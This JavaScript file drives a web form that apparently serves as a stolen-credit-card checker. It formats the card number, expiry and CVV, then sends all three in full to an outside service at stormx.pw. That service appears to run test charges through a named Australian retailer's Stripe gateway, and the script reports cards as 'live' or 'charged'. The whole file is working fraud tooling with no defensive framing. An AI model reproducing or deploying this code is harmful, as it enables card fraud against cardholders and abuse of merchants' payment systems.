
const cardInput = document.getElementById('cardNumber');
const expiryInput = document.getElementById('expiry');
const cvvInput = document.getElementById('cvv');
const form = document.getElementById('ccForm');
const checkBtn = document.getElementById('checkBtn');
const resultBox = document.getElementById('resultBox');

cardInput.addEventListener('input', function (e) {
    let value = e.target.value.replace(/\s/g, '');
    let formattedValue = value.match(/.{1,4}/g)?.join(' ') || value;
    e.target.value = formattedValue;
});


expiryInput.addEventListener('input', function (e) {
    let value = e.target.value.replace(/\D/g, '');
    if (value.length >= 2) {
        value = value.slice(0, 2) + '/' + value.slice(2, 4);
    }
    e.target.value = value;
});

cvvInput.addEventListener('input', function (e) {
    e.target.value = e.target.value.replace(/\D/g, '');
});

form.addEventListener('submit', async function (e) {
    e.preventDefault();

    const cardNumber = cardInput.value.replace(/\s/g, '');
    const expiry = expiryInput.value;
    const cvv = cvvInput.value;


    if (!cardNumber || !expiry || !cvv) {
        showResult('error', 'Please fill all fields!');
        return;
    }


    const [month, year] = expiry.split('/');
    if (!month || !year) {
        showResult('error', 'Invalid expiry format!');
        return;
    }
    const fullYear = '20' + year;

    resultBox.classList.add('hidden');


    checkBtn.disabled = true;
    checkBtn.innerHTML = '<span class="spinner"></span>Checking...';

    try {

        const apiUrl = `https://stripe.stormx.pw/gateway=autostripe/key=darkboy/site=buildersdiscountwarehouse.com.au/cc=${cardNumber}|${month}|${fullYear}|${cvv}`;

        const response = await fetch(apiUrl);
        const data = await response.text();

        setTimeout(() => {

            if (data.toLowerCase().includes('success') ||
                data.toLowerCase().includes('approved') ||
                data.toLowerCase().includes('live') ||
                data.toLowerCase().includes('charged')) {
                showResult('success', data);
            } else {
                showResult('error', data);
            }

            checkBtn.disabled = false;
            checkBtn.innerHTML = 'Check Card';
        }, 800);

    } catch (error) {
        setTimeout(() => {
            showResult('error', 'Invalid card details.');

            checkBtn.disabled = false;
            checkBtn.innerHTML = 'Check Card';
        }, 800);
    }
});

function showResult(type, message) {
    resultBox.classList.remove('hidden', 'success', 'error');
    resultBox.classList.add(type);

    const icon = type === 'success' ? '✅' : '❌';
    const title = type === 'success' ? 'Success!' : 'Error!';

    resultBox.innerHTML = `<span class="result-icon">${icon}</span><strong>${title}</strong><br><br>${message}`;
}
